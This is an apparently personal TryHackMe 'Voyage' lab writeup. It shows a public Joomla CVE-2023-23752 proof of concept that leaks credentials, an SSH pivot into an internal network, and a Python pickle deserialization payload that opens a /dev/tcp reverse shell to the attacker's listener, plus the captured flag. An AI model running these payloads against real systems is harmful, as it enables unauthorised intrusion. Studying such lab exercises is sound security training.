# <div align="center">[Voyage - TryHackMe writeup](https://tryhackme.com/room/voyage)</div>

<div align="center">A Joomla web exploit, an SSH pivot into an internal network, and an insecure pickle deserialization leading to RCE.</div>

<div align="center"> <img alt="Difficulty: Medium" src="https://img.shields.io/badge/Difficulty-Medium-orange" /> <img alt="OS: Linux" src="https://img.shields.io/badge/OS-Linux-blue" /> </div>

<p align="center"><img src="images/01-banner.png" alt="Voyage" width="500" /></p>

## Introduction

<p align="center"><img src="images/02-intro.png" alt="Introduction" /></p>

## Initial Recon - Scanning the Target

I started the Voyage room with a standard port/service scan to see what the target exposed. A quick `nmap` revealed three interesting services:

```
nmap -sV -sC 10.10.65.223
```

Key results (summary):

- `22/tcp` - **ssh** (OpenSSH 9.6p1)
- `80/tcp` - **http** (Apache / Joomla)
- `2222/tcp` - **alternate ssh**

The web server identified itself as **Joomla** and the site included a `robots.txt` listing many admin paths. I browsed the site to get a feel for the application.

<p align="center"><img src="images/03-joomla-site.png" alt="Joomla site" /></p>

## Joomla CVE-2023-23752 - quick win

While inspecting the site and source,

<p align="center"><img src="images/04-source-cve.png" alt="Source inspection" /></p>

I noticed the application appeared vulnerable to **CVE-2023-23752**. I cloned a public PoC and ran it against the target:

```
git clone https://github.com/adhikara13/CVE-2023-23752
cd CVE-2023-23752
python3 CVE-2023-23752.py -u 10.10.65.223 -o test.txt
```

Output:

```
[+] => Vulnerable 10.10.65.223
User: root Password: RootPassword@1234 Database: joomla_db
File Saved => test.txt
```

The exploit returned credentials that looked usable, so I attempted SSH to the alternate port:

```
ssh root@10.10.65.223 -p 2222
```

Once I had a shell, I checked the shell history and `/etc/hosts`, looking for clues or internal network information:

```
cat .bash_history
cat /etc/hosts
```

`/etc/hosts` revealed an internal IP on a private network: `192.168.100.12`. That meant there were likely internal services not directly reachable from my attack box.

## Internal network reconnaissance & pivoting

I scanned the internal network from the container using `nmap 192.168.100.10/24` and found another web application running on `192.168.100.12:5000` (a Joomla-based app on port **5000**). I had two options: pivot or port-forward. I chose an SSH local port forward to expose the internal web app to my host:

```
ssh -L 5000:192.168.100.12:5000 -p 2222 root@10.10.65.223 -N
```

Then I opened `http://localhost:5000` in my browser. The app accepted default `admin:admin` credentials and, crucially, did **not validate the password properly**.

## Insecure session cookie to insecure deserialization (pickle)

I opened a second SSH session into the container so I could interact with the internal web app locally and observe requests/responses. I used `curl` to login:

```
curl -i -v -X POST http://127.0.0.1:5000/ \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "username=admin&password=admin"
```

In the response headers I noticed a suspicious `Set-Cookie` value:

```
Set-Cookie: session_data=80049526000000000000007d94288c0475736572948c0561646d696e948c07726576656e7565948c05383530303094752e; Path=/
```

That `session_data` value looked like an encoded Python object, a strong hint of insecure deserialization (Python `pickle`). To confirm, I wrote a tiny decoder.

I created `decode.py` with `nano`:

```
nano decode.py
```

and pasted:

```python
import sys, pickle, base64, binascii
if len(sys.argv) != 2:
    sys.exit(f"Usage: {sys.argv[0]} <cookie>")
c = sys.argv[1]
try:
    data = binascii.unhexlify(c)
except Exception:
    data = base64.b64decode(c)
print(pickle.loads(data))
```

Then I ran the decoder against the cookie value:

```
python3 decode.py 80049526000000000000007d94288c0475736572948c0561646d696e948c07726576656e7565948c05383530303094752e
# => {'user': 'admin', 'revenue': '85000'}
```

Confirmed, the cookie contained a pickled Python object, allowing RCE via a malicious pickle.

## Crafting a pickle-based reverse shell

I wrote a short Python script to generate a pickle payload that executes a reverse shell via `subprocess.Popen`. The script (save as `payload.py`) was:

```python
import pickle, subprocess, binascii
class Exploit:
    def __reduce__(self):
        cmd = "bash -i >& /dev/tcp/<vpn ip>/4444 0>&1"
        return (subprocess.Popen, (["bash", "-c", cmd],))
payload = pickle.dumps(Exploit())
print(binascii.hexlify(payload).decode())
```

I ran a netcat listener on my attacking machine to catch the reverse shell:

```
nc -lnvp 4444
# listening on [any] 4444 ...
```

Then I injected the hex-encoded payload directly into the `session_data` cookie using `curl`. The injected cookie I used was (full hex string):

```
curl 127.0.0.1:5000 \
  -H 'Cookie: session_data=80049559000000000000008c0a73756270726f63657373948c05506f70656e9493945d94288c0462617368948c022d63948c2a62617368202d69203e26202f6465762f7463702f31302e31372e33302e3132302f3434343420303e26319465859452942e'
```

Shortly after injecting the cookie, my netcat listener received a connection:

```
$ nc -lnvp 4444
listening on [any] 4444 ...
connect to [10.17.30.120] from (UNKNOWN) [10.10.65.223] 44818
bash: cannot set terminal process group (1): Inappropriate ioctl for device
bash: no job control in this shell
root@d221f7bc7bf8:/finance-app#
```

I now had an interactive shell inside the internal container as `root`.

## Capturing the user flag

From the shell I immediately checked the usual locations and captured the user flag:

```
cat /root/user.txt
# THM{ee346612fb944085af0dd2cd677b1902}
```

Thank you
